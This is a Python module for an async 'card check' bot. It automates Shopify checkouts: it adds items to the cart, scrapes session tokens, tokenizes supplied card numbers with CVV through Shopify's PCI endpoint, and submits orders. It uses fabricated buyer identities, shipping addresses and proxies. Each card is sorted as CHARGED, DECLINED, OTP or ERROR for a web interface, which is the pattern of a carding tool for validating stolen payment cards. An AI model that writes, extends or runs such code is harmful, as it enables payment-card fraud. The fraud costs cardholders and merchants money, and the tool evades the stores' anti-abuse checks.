"""Shopify checkout card check (async).

Flow: cart/add.js -> /checkout/ -> session token scrape -> Proposal (GraphQL)
-> delivery Proposal -> PCI tokenize -> SubmitForCompletion -> PollForReceipt.

Ported from the sample bot's process_card() to aiohttp, with status buckets
for the web UI: CHARGED / DECLINED / OTP / ERROR.
"""
import asyncio
import base64
import json
import random
import re
import time

import aiohttp

from .queries import QUERY_PROPOSAL_SHIPPING, QUERY_PROPOSAL_DELIVERY, MUTATION_SUBMIT, QUERY_POLL

UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36")

ADDRESSES = {
    "US": ("123 Main St", "New York", "10080", "NY", "US", "2194157586"),
    "CA": ("88 Queen St", "Toronto", "M5J2J3", "ON", "CA", "4165550198"),
    "GB": ("221B Baker Street", "London", "NW1 6XE", "LND", "GB", "2079460123"),
    "IN": ("221B MG Road", "Mumbai", "400001", "MH", "IN", "+91 9876543210"),
    "AE": ("Burj Tower", "Dubai", "00000", "DU", "AE", "+971 50 123 4567"),
    "HK": ("Nathan 88", "Kowloon", "000000", "KL", "HK", "+852 5555 5555"),
    "CN": ("8 Zhongguancun", "Beijing", "100080", "BJ", "CN", "1062512345"),
    "CH": ("Gotthardstrasse 17", "Schweiz", "6430", "SZ", "CH", "445512345"),
    "AU": ("1 Martin Place", "Sydney", "2000", "NSW", "AU", "291234567"),
    "NZ": ("1 Queen Street", "Auckland", "1010", "AUK", "NZ", "9212345"),
    "SG": ("10 Marina Blvd", "Singapore", "018983", "SG", "SG", "61234567"),
}

DECLINE_CODES = {
    "CARD_DECLINED", "INSUFFICIENT_FUNDS", "DO_NOT_HONOR", "EXPIRED_CARD",
    "INCORRECT_CVV", "INCORRECT_ZIP", "INCORRECT_NUMBER", "INVALID_CARD",
    "INVALID_CVV", "INVALID_EXPIRY", "PAYMENT_FAILED", "GENERIC_ERROR",
    "CARD_EXPIRED", "PROCESSING_ERROR", "TRANSACTION_NOT_ALLOWED",
    "CARD_NOT_SUPPORTED", "INVALID_ACCOUNT", "CARD_DECLINED_INSUFFICIENT_FUNDS",
}
DECLINE_HINTS = ("DECLIN", "INSUFFICIENT", "DO NOT HONOR", "DO_NOT_HONOR", "EXPIRED",
                 "INCORRECT", "INVALID", "CVV", "AVS", "ZIP", "FRAUD", "NOT PERMITTED",
                 "NOT ALLOWED", "NOT SUPPORTED", "HONOR")

FIRST_NAMES = ["James", "John", "Robert", "Michael", "William", "David", "Mary",
               "Patricia", "Jennifer", "Linda", "Daniel", "Sarah", "Emily", "Chris"]
LAST_NAMES = ["Smith", "Johnson", "Williams", "Brown", "Jones", "Garcia", "Miller",
              "Davis", "Rodriguez", "Wilson", "Taylor", "Thomas"]
MAILBOXES = ["gmail.com", "yahoo.com", "outlook.com"]


def outcome(status, response, site="", price=0.0, currency="USD",
            gate="Shopify Payments", ms=0.0, bucket=None):
    if bucket is None:
        if status in ("CHARGED", "PASSED"):
            bucket = "charged"
        elif status in ("DECLINED", "OTP"):
            bucket = "dead"
        else:
            bucket = "error"
    try:
        price = float(price)
    except (TypeError, ValueError):
        price = 0.0
    return {
        "status": status,
        "bucket": bucket,
        "response": str(response)[:120] if response is not None else "",
        "site": site,
        "price": round(price, 2),
        "currency": currency or "USD",
        "gate": gate or "",
        "time": round(ms, 2),
    }


def pick_address(host):
    h = (host or "").lower().split(":")[0]
    if h.endswith(".ca"):
        return ADDRESSES["CA"]
    if h.endswith(".co.uk") or h.endswith(".uk"):
        return ADDRESSES["GB"]
    if h.endswith(".com.au") or h.endswith(".au"):
        return ADDRESSES["AU"]
    if h.endswith(".co.nz") or h.endswith(".nz"):
        return ADDRESSES["NZ"]
    if h.endswith(".in"):
        return ADDRESSES["IN"]
    if h.endswith(".ae"):
        return ADDRESSES["AE"]
    if h.endswith(".hk"):
        return ADDRESSES["HK"]
    if h.endswith(".cn"):
        return ADDRESSES["CN"]
    if h.endswith(".ch"):
        return ADDRESSES["CH"]
    if h.endswith(".sg"):
        return ADDRESSES["SG"]
    return ADDRESSES["US"]


def eb(text, start, end):
    """Extract between two markers, same contract as the sample's eb()."""
    if not text or not start or not end:
        return None
    try:
        if start in text:
            parts = text.split(start, 1)
            if len(parts) > 1 and end in parts[1]:
                val = parts[1].split(end, 1)[0]
                return val or None
    except Exception:
        pass
    return None


def clean_code(message):
    if not message:
        return "UNKNOWN_ERROR"
    msg = str(message)
    for pat in (r"(PAYMENTS_[A-Z_]+)", r"(CARD_[A-Z_]+)", r"([A-Z]+_[A-Z]+_[A-Z_]+)",
                r"([A-Z]+_[A-Z_]+)"):
        for x in re.findall(pat, msg):
            if x and "_" in x and len(x) < 50:
                return x.strip("{}:'\" ")
    return msg[:100]


def classify(message):
    """Return DECLINED when the text reads like a card/payment decline, else ERROR."""
    code = clean_code(message)
    if code in DECLINE_CODES:
        return "DECLINED"
    up = str(message).upper()
    if any(h in up for h in DECLINE_HINTS):
        return "DECLINED"
    return "ERROR"


def _person():
    fn = random.choice(FIRST_NAMES)
    ln = random.choice(LAST_NAMES)
    return fn, ln, f"{fn.lower()}.{ln.lower()}@{random.choice(MAILBOXES)}"


def _base_headers(origin):
    return {
        "User-Agent": UA,
        "Accept": "application/json, text/plain, */*",
        "Accept-Language": "en-US,en;q=0.9",
        "Origin": origin,
        "Referer": origin + "/",
        "sec-fetch-site": "same-origin",
    }


async def _gql(session, url, params, headers, payload, proxy):
    try:
        async with session.post(url, params=params, headers=headers, json=payload,
                                proxy=proxy) as r:
            return r, await r.text()
    except Exception as e:
        return None, f"{type(e).__name__}: {e}"


async def check_shopify(card, site, variant, proxy_url=None, timeout=40):
    """Run one Shopify checkout attempt. Returns outcome dict; never raises."""
    t0 = time.time()
    host = site["host"]
    origin = f"https://{host}"
    cc, mes, ano, cvv = card["cc"], card["mes"], card["ano"], card["cvv"]
    proxy = proxy_url or None
    gate = "Shopify Payments"
    cur = "USD"

    def finish(status, response, price=0.0, bucket=None):
        return outcome(status, response, host, price, cur, gate,
                       (time.time() - t0), bucket)

    try:
        conn = aiohttp.TCPConnector(ssl=False)
        jar = aiohttp.CookieJar(unsafe=True)
        async with aiohttp.ClientSession(connector=conn, cookie_jar=jar,
                                         timeout=aiohttp.ClientTimeout(total=timeout)) as s:
            base = _base_headers(origin)
            fn, ln, em = _person()
            st, ct, zc, zn, cc_c, ph = pick_address(host)
            a2 = ""

            # ---------- 1. cart ----------
            candidates = []
            if variant and variant.get("id"):
                candidates.append(variant)
            for v in (site.get("variants") or []):
                if variant and v.get("id") == variant.get("id"):
                    continue
                candidates.append(v)
            candidates = candidates[:4]
            if not candidates:
                return finish("ERROR", "No product variant")

            chosen = None
            last_cart = ""
            for idx, v in enumerate(candidates):
                form = {"id": str(v["id"]), "quantity": "1"}
                ch_headers = {**base, "Content-Type": "application/x-www-form-urlencoded",
                              "Accept": "application/json, text/javascript, */*; q=0.01",
                              "Referer": origin + "/"}
                try:
                    async with s.post(f"{origin}/cart/add.js", data=form,
                                      headers=ch_headers, proxy=proxy) as cr:
                        if cr.status == 200:
                            await cr.read()
                            chosen = v
                            break
                        last_cart = f"Cart {cr.status}"
                        await cr.read()
                except Exception as e:
                    last_cart = f"Cart err {type(e).__name__}"
                if idx == 0 and not chosen:
                    try:
                        async with s.post(f"{origin}/cart/add.js",
                                          json={"items": [{"id": int(v["id"]), "quantity": 1}]},
                                          headers={**base, "Content-Type": "application/json"},
                                          proxy=proxy) as cr:
                            if cr.status == 200:
                                await cr.read()
                                chosen = v
                                break
                            await cr.read()
                    except Exception:
                        pass
            if not chosen:
                return finish("ERROR", last_cart or "Cart failed")
            vid = str(chosen["id"])

            # ---------- 2. checkout page ----------
            ck_headers = {**base, "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
                          "Sec-Fetch-Dest": "document", "Sec-Fetch-Mode": "navigate",
                          "Sec-Fetch-User": "?1"}
            async with s.post(f"{origin}/checkout/", headers=ck_headers, proxy=proxy,
                              allow_redirects=True) as resp:
                curl = str(resp.url)
                txt = await resp.text(errors="ignore")
                page_status = resp.status
                sst = (resp.headers.get("X-Checkout-One-Session-Token")
                       or resp.headers.get("x-checkout-one-session-token"))

            if "/password" in curl:
                return finish("ERROR", "Password protected")
            if "/login" in curl.lower():
                return finish("ERROR", "Login required")
            if page_status >= 500:
                return finish("ERROR", f"Checkout HTTP {page_status}")
            if not txt or len(txt) < 200:
                return finish("ERROR", f"Checkout page {page_status} empty")

            m = re.search(r"/checkouts/cn/([^/?]+)", curl)
            atk = m.group(1) if m else curl.rstrip("/").split("/")[-1].split("?")[0]
            ue = txt.replace("&quot;", '"').replace("&amp;", "&")

            if not sst:
                for a1, b1 in (('name="serialized-sessionToken" content="&quot;', "&quot;"),
                               ('name="serialized-sessionToken" content="', '"'),
                               ('"serializedSessionToken":"', '"'),
                               ('data-session-token="', '"'),
                               ('"sessionToken":"', '"')):
                    sst = eb(txt, a1, b1)
                    if sst:
                        break
                if sst and sst.startswith("&quot;"):
                    sst = sst.replace("&quot;", "")
                sst = sst.strip('"') if sst else None

            qt = eb(txt, "queueToken&quot;:&quot;", "&quot;") or eb(txt, '"queueToken":"', '"') or ""
            sid = eb(txt, "stableId&quot;:&quot;", "&quot;") or eb(txt, '"stableId":"', '"') or ""
            mch = (eb(txt, "ProductVariantMerchandise/", "&quot;")
                   or eb(txt, '"merchandiseId":"gid://shopify/ProductVariantMerchandise/', '"')
                   or vid)
            mch = str(mch).strip('"')

            if 'currencyCode":"' in ue:
                cur = eb(ue, '"currencyCode":"', '"') or "USD"
            cur = cur.strip().upper()[:3] or "USD"

            sub = (eb(txt, "subtotalBeforeTaxesAndShipping&quot;:{&quot;value&quot;:{&quot;amount&quot;:&quot;", "&quot;")
                   or eb(txt, '"subtotalBeforeTaxesAndShipping":{"value":{"amount":"', '"'))
            if not sub:
                pm = re.search(r'"price":\s*"([\d.]+)"', txt)
                sub = pm.group(1) if pm else (f"{chosen['price']:.2f}" if chosen.get("price") else "0.01")
            try:
                if float(sub) <= 0 and chosen.get("price"):
                    sub = f"{chosen['price']:.2f}"
                elif float(sub) <= 0:
                    sub = "0.01"
            except (TypeError, ValueError):
                sub = "0.01"

            bid = None
            bm = re.search(r'"commitSha"\s*:\s*"([a-f0-9]{40})"', ue)
            if bm:
                bid = bm.group(1)
            stok = eb(txt, 'name="serialized-sourceToken" content="', '"')
            if stok:
                stok = stok.replace("&quot;", "").strip('"')
            isig = None
            im = re.search(r'checkoutCardsinkCallerIdentificationSignature":"([^"]+)"', ue)
            if im:
                isig = im.group(1)

            if not sst:
                return finish("ERROR", "No session token")

            H = {**base, "Content-Type": "application/json",
                 "shopify-checkout-client": "checkout-web/1.0",
                 "shopify-checkout-source": f'id="{atk}", type="cn"',
                 "x-checkout-one-session-token": sst,
                 "sec-fetch-dest": "empty", "sec-fetch-mode": "cors"}
            if bid:
                H["x-checkout-web-build-id"] = bid
                H["x-checkout-web-deploy-stage"] = "production"
                H["x-checkout-web-server-handling"] = "fast"
                H["x-checkout-web-server-rendering"] = "yes"
            if stok:
                H["x-checkout-web-source-id"] = stok

            # ---------- 3. first Proposal (shipping rates) ----------
            jd = {"query": QUERY_PROPOSAL_SHIPPING, "variables": {
                "sessionInput": {"sessionToken": sst}, "queueToken": qt,
                "discounts": {"lines": [], "acceptUnexpectedDiscounts": True},
                "delivery": {"deliveryLines": [{
                    "destination": {"partialStreetAddress": {
                        "address1": st, "address2": a2, "city": ct, "countryCode": cc_c,
                        "postalCode": zc, "firstName": fn, "lastName": ln,
                        "zoneCode": zn, "phone": ph}},
                    "selectedDeliveryStrategy": {"deliveryStrategyMatchingConditions": {
                        "estimatedTimeInTransit": {"any": True}, "shipments": {"any": True}},
                        "options": {}},
                    "targetMerchandiseLines": {"any": True},
                    "deliveryMethodTypes": ["SHIPPING"],
                    "expectedTotalPrice": {"any": True},
                    "destinationChanged": True}],
                    "noDeliveryRequired": [], "useProgressiveRates": False,
                    "prefetchShippingRatesStrategy": None, "supportsSplitShipping": True},
                "deliveryExpectations": {"deliveryExpectationLines": []},
                "merchandise": {"merchandiseLines": [{
                    "stableId": sid or "1",
                    "merchandise": {"productVariantReference": {
                        "id": f"gid://shopify/ProductVariantMerchandise/{mch}",
                        "variantId": f"gid://shopify/ProductVariant/{vid}",
                        "properties": [], "sellingPlanId": None, "sellingPlanDigest": None}},
                    "quantity": {"items": {"value": 1}},
                    "expectedTotalPrice": {"value": {"amount": sub, "currencyCode": cur}},
                    "lineComponentsSource": None, "lineComponents": []}]},
                "payment": {"totalAmount": {"any": True}, "paymentLines": [],
                            "billingAddress": {"streetAddress": {
                                "address1": st, "address2": a2, "city": ct,
                                "countryCode": cc_c, "postalCode": zc,
                                "firstName": fn, "lastName": ln, "zoneCode": zn, "phone": ph}}},
                "buyerIdentity": {"customer": {"presentmentCurrency": cur, "countryCode": cc_c},
                                  "email": em, "emailChanged": False, "phoneCountryCode": cc_c,
                                  "marketingConsent": [{"email": {"value": em}}],
                                  "shopPayOptInPhone": {"countryCode": cc_c}, "rememberMe": False},
                "tip": {"tipLines": []},
                "taxes": {"proposedAllocations": None,
                          "proposedTotalAmount": {"value": {"amount": "0", "currencyCode": cur}},
                          "proposedTotalIncludedAmount": None,
                          "proposedMixedStateTotalAmount": None, "proposedExemptions": []},
                "note": {"message": None, "customAttributes": []},
                "localizationExtension": {"fields": []}, "nonNegotiableTerms": None,
                "scriptFingerprint": {"signature": None, "signatureUuid": None,
                                      "lineItemScriptChanges": [], "paymentScriptChanges": [],
                                      "shippingScriptChanges": []},
                "optionalDuties": {"buyerRefusesDuties": False}},
                "operationName": "Proposal"}
            params = {"operationName": "Proposal"}
            gq = f"{origin}/checkouts/unstable/graphql"

            resp, rt_ = await _gql(s, gq, params, H, jd, proxy)
            if not resp:
                return finish("ERROR", "Proposal request failed")
            if resp.status in (401, 403) and ("captcha" in rt_.lower() or "blocked" in rt_.lower()):
                return finish("ERROR", "CAPTCHA_REQUIRED")
            await asyncio.sleep(2)
            resp, rt_ = await _gql(s, gq, params, H, jd, proxy)
            if not resp:
                return finish("ERROR", "Proposal request failed")
            if resp.status >= 500:
                return finish("ERROR", f"Proposal HTTP {resp.status}")
            if "CAPTCHA" in rt_.upper() or "HCAPTCHA" in rt_.upper():
                return finish("ERROR", "CAPTCHA_REQUIRED")
            try:
                rj = json.loads(rt_)
            except Exception:
                return finish("ERROR", "Bad Proposal JSON")
            if "errors" in rj and not rj.get("data"):
                msg = "; ".join(str(e.get("message", "")) for e in rj["errors"][:2])
                return finish("ERROR", f"GQL: {msg[:90]}")
            try:
                sess_ = rj["data"]["session"]
                neg = sess_["negotiate"]
                res = neg["result"]
                rty = res.get("__typename", "")
                if rty == "CheckpointDenied":
                    return finish("ERROR", "Checkpoint Denied")
                if rty == "Throttled":
                    return finish("ERROR", "Throttled")
                if rty == "NegotiationResultFailed":
                    return finish("ERROR", "Negotiation failed")
                cpd = res.get("checkpointData")
                sel = res["sellerProposal"]
                dv = sel.get("delivery")
                rt = sel["runningTotal"]["value"]["amount"]
                price = float(rt)
            except (KeyError, TypeError, ValueError) as e:
                return finish("ERROR", f"Parse: {type(e).__name__}")

            dst, shp = "", 0.0
            if dv and dv.get("__typename") == "FilledDeliveryTerms":
                dl = dv.get("deliveryLines") or [{}]
                av = dl[0].get("availableDeliveryStrategies", []) if dl else []
                if av:
                    best = av[0]
                    for cand in av:
                        try:
                            if float(cand.get("amount", {}).get("value", {}).get("amount", 0)) < \
                                    float(best.get("amount", {}).get("value", {}).get("amount", 0)):
                                best = cand
                        except (TypeError, ValueError):
                            pass
                    dst = best.get("handle", "")
                    try:
                        shp = float(best.get("amount", {}).get("value", {}).get("amount", "0"))
                    except (TypeError, ValueError):
                        shp = 0.0

            txm = 0.0
            try:
                tx = sel.get("tax", {})
                if tx.get("__typename") == "FilledTaxTerms":
                    txm = float(tx.get("totalTaxAmount", {}).get("value", {}).get("amount", "0"))
            except (TypeError, ValueError):
                txm = 0.0

            pid = None
            pd = sel.get("payment", {})
            if pd.get("__typename") == "FilledPaymentTerms":
                for mt in pd.get("availablePaymentLines", []):
                    pmm = mt.get("paymentMethod", {})
                    if pmm.get("paymentMethodIdentifier"):
                        pid = pmm.get("paymentMethodIdentifier")
                        gate = (pmm.get("extensibilityDisplayName")
                                or pmm.get("name") or "Shopify Payments")
                        break
            if not pid:
                return finish("ERROR", "No payment method")
            price = float(rt) + shp + txm

            # ---------- 4. second Proposal (lock delivery) ----------
            jd["query"] = QUERY_PROPOSAL_DELIVERY
            dl0 = jd["variables"]["delivery"]["deliveryLines"][0]
            dl0["selectedDeliveryStrategy"] = {
                "deliveryStrategyByHandle": {"handle": dst or "", "customDeliveryRate": False},
                "options": {}}
            dl0["targetMerchandiseLines"] = {"lines": [{"stableId": sid or "1"}]}
            dl0["expectedTotalPrice"] = {"value": {"amount": str(shp), "currencyCode": cur}}
            dl0["destinationChanged"] = False
            jd["variables"]["taxes"]["proposedTotalAmount"]["value"]["amount"] = str(txm)
            jd["variables"]["buyerIdentity"]["shopPayOptInPhone"]["number"] = ph

            resp, rt_ = await _gql(s, gq, params, H, jd, proxy)
            if not resp:
                return finish("ERROR", "Delivery request failed", price)
            if "CAPTCHA" in rt_.upper():
                return finish("ERROR", "CAPTCHA delivery", price)

            # ---------- 5. tokenize card ----------
            pl = {"credit_card": {"number": cc, "month": int(mes), "year": int(ano),
                                  "verification_value": cvv, "start_month": None,
                                  "start_year": None, "issue_number": "",
                                  "name": f"{fn} {ln}"},
                  "payment_session_scope": host}
            vh = {"Content-Type": "application/json", "Accept": "application/json",
                  "Accept-Language": "en-US,en;q=0.9",
                  "Origin": "https://checkout.pci.shopifyinc.com",
                  "Referer": "https://checkout.pci.shopifyinc.com/build/a8e4a94/number-ltr.html",
                  "User-Agent": UA}
            if isig:
                vh["shopify-identification-signature"] = isig
            try:
                async with s.post("https://checkout.pci.shopifyinc.com/sessions", json=pl,
                                  headers=vh, proxy=proxy) as resp:
                    td = await resp.json(content_type=None)
            except Exception as e:
                return finish("ERROR", f"Token: {type(e).__name__}", price)
            tok = td.get("id") if isinstance(td, dict) else None
            if not tok:
                return finish("ERROR", "No payment token", price)

            # ---------- 6. SubmitForCompletion ----------
            sv = {"input": {
                "sessionInput": {"sessionToken": sst}, "queueToken": qt,
                "discounts": {"lines": [], "acceptUnexpectedDiscounts": True},
                "delivery": {"deliveryLines": [{
                    "destination": {"streetAddress": {
                        "address1": st, "address2": a2, "city": ct, "countryCode": cc_c,
                        "postalCode": zc, "firstName": fn, "lastName": ln,
                        "zoneCode": zn, "phone": ph}},
                    "selectedDeliveryStrategy": {
                        "deliveryStrategyByHandle": {"handle": dst or "", "customDeliveryRate": False},
                        "options": {"phone": ph}},
                    "targetMerchandiseLines": {"lines": [{"stableId": sid or "1"}]},
                    "deliveryMethodTypes": ["SHIPPING"],
                    "expectedTotalPrice": {"value": {"amount": str(shp), "currencyCode": cur}},
                    "destinationChanged": False}],
                    "noDeliveryRequired": [], "useProgressiveRates": True,
                    "prefetchShippingRatesStrategy": None, "supportsSplitShipping": True},
                "merchandise": {"merchandiseLines": [{
                    "stableId": sid or "1",
                    "merchandise": {"productVariantReference": {
                        "id": f"gid://shopify/ProductVariantMerchandise/{mch}",
                        "variantId": f"gid://shopify/ProductVariant/{vid}",
                        "properties": [], "sellingPlanId": None, "sellingPlanDigest": None}},
                    "quantity": {"items": {"value": 1}},
                    "expectedTotalPrice": {"value": {"amount": sub, "currencyCode": cur}},
                    "lineComponentsSource": None, "lineComponents": []}]},
                "payment": {"totalAmount": {"any": True}, "paymentLines": [{
                    "paymentMethod": {"directPaymentMethod": {
                        "paymentMethodIdentifier": pid, "sessionId": tok,
                        "billingAddress": {"streetAddress": {
                            "address1": st, "address2": a2, "city": ct, "countryCode": cc_c,
                            "postalCode": zc, "firstName": fn, "lastName": ln,
                            "zoneCode": zn, "phone": ph}},
                        "cardSource": None}},
                    "amount": {"value": {"amount": rt, "currencyCode": cur}},
                    "dueAt": None}],
                    "billingAddress": {"streetAddress": {
                        "address1": st, "address2": a2, "city": ct, "countryCode": cc_c,
                        "postalCode": zc, "firstName": fn, "lastName": ln,
                        "zoneCode": zn, "phone": ph}}},
                "buyerIdentity": {"customer": {"presentmentCurrency": cur, "countryCode": cc_c},
                                  "email": em, "emailChanged": False, "phoneCountryCode": cc_c,
                                  "marketingConsent": [{"email": {"value": em}}],
                                  "shopPayOptInPhone": {"number": ph, "countryCode": cc_c},
                                  "rememberMe": False},
                "taxes": {"proposedAllocations": None,
                          "proposedTotalAmount": {"value": {"amount": str(txm), "currencyCode": cur}},
                          "proposedTotalIncludedAmount": None,
                          "proposedMixedStateTotalAmount": None, "proposedExemptions": []},
                "tip": {"tipLines": []}, "note": {"message": None, "customAttributes": []},
                "localizationExtension": {"fields": []}, "nonNegotiableTerms": None,
                "optionalDuties": {"buyerRefusesDuties": False}},
                "attemptToken": atk, "metafields": [],
                "analytics": {"requestUrl": curl}}
            if cpd:
                sv["input"]["checkpointData"] = cpd
            sj = {"query": MUTATION_SUBMIT, "variables": sv, "operationName": "SubmitForCompletion"}
            params2 = {"operationName": "SubmitForCompletion"}

            resp, txt2 = await _gql(s, gq, params2, H, sj, proxy)
            if not resp:
                return finish("ERROR", "Submit request failed", price)
            if "CAPTCHA" in txt2.upper():
                return finish("ERROR", "CAPTCHA submit", price)
            if "Your order total has changed." in txt2:
                return finish("ERROR", "Site not supported", price)
            if "The requested payment method is not available." in txt2:
                return finish("ERROR", "Payment not available", price)
            try:
                rj2 = json.loads(txt2)
                sd = rj2.get("data", {}).get("submitForCompletion", {})
            except Exception:
                return finish("ERROR", "Bad submit JSON", price)
            if not sd:
                errs = rj2.get("errors", []) if isinstance(rj2, dict) else []
                code = errs[0].get("code") or errs[0].get("message") if errs else ""
                if code:
                    return finish(classify(code), clean_code(code), price)
                return finish("ERROR", "Empty submit", price)

            rty2 = sd.get("__typename", "")
            rid = None
            if rty2 in ("SubmitSuccess", "SubmittedForCompletion", "SubmitAlreadyAccepted"):
                rc = sd.get("receipt") or {}
                if not rc:
                    return finish("ERROR", "No receipt", price)
                if rc.get("__typename") == "ProcessedReceipt":
                    return finish("CHARGED", "ORDER_PLACED", price)
                if rc.get("__typename") == "ActionRequiredReceipt":
                    return finish("OTP", "OTP_REQUIRED", price)
                if rc.get("__typename") == "FailedReceipt":
                    pe = rc.get("processingError") or {}
                    msg = pe.get("messageUntranslated") or pe.get("code") or "PAYMENT_FAILED"
                    code = pe.get("code") or ""
                    return finish(classify(f"{code} {msg}"), clean_code(msg) or clean_code(code), price)
                rid = rc.get("id")
                if not rid:
                    return finish("ERROR", "No receipt ID", price)
            elif rty2 == "SubmitFailed":
                reason = sd.get("reason", "Unknown")
                return finish(classify(reason), clean_code(reason), price)
            elif rty2 == "SubmitRejected":
                errs = sd.get("errors") or []
                code = ""
                msg = ""
                for e in errs:
                    code = e.get("code", "") or code
                    if e.get("localizedMessage") or e.get("nonLocalizedMessage"):
                        msg = e.get("localizedMessage") or e.get("nonLocalizedMessage")
                text = msg or code or "Submit Rejected"
                return finish(classify(f"{code} {text}"), clean_code(msg or code or "Submit Rejected"), price)
            elif rty2 == "Throttled":
                return finish("ERROR", "Throttled", price)
            elif rty2 == "CheckpointDenied":
                return finish("ERROR", "Checkpoint Denied", price)
            else:
                rc = sd.get("receipt") or {}
                rid = rc.get("id")
                if not rid:
                    return finish("ERROR", "No receipt", price)

            # ---------- 7. PollForReceipt ----------
            pj = {"query": QUERY_POLL,
                  "variables": {"receiptId": rid, "sessionToken": sst},
                  "operationName": "PollForReceipt"}
            params3 = {"operationName": "PollForReceipt"}
            await asyncio.sleep(2.5)
            last_txt = ""
            for _ in range(4):
                resp, ft = await _gql(s, gq, params3, H, pj, proxy)
                last_txt = ft
                if not resp:
                    await asyncio.sleep(2)
                    continue
                if "CAPTCHA" in ft.upper():
                    return finish("ERROR", "CAPTCHA poll", price)
                try:
                    pr = json.loads(ft)
                except Exception:
                    await asyncio.sleep(2)
                    continue
                rd = pr.get("data", {}).get("receipt") or {}
                tn = rd.get("__typename", "") if isinstance(rd, dict) else ""
                if tn == "ProcessedReceipt":
                    return finish("CHARGED", "ORDER_PLACED", price)
                if tn == "FailedReceipt":
                    pe = rd.get("processingError") or {}
                    code = pe.get("code") or ""
                    msg = pe.get("messageUntranslated") or ""
                    text = msg or code or "PAYMENT_FAILED"
                    return finish(classify(f"{code} {msg}"), clean_code(msg) or clean_code(code), price)
                if tn == "ActionRequiredReceipt":
                    return finish("OTP", "OTP_REQUIRED", price)
                if tn in ("ProcessingReceipt", "WaitingReceipt"):
                    await asyncio.sleep(3)
                    continue
                break
            if "WaitingReceipt" in (last_txt or ""):
                return finish("ERROR", "PENDING_TIMEOUT", price)
            return finish("ERROR", "Unknown Result", price)
    except asyncio.TimeoutError:
        return outcome("ERROR", "Timeout", host, 0.0, cur, gate, (time.time() - t0) * 1000)
    except Exception as e:
        return outcome("ERROR", f"{type(e).__name__}: {e}"[:100], host, 0.0, cur, gate,
                       (time.time() - t0) * 1000)
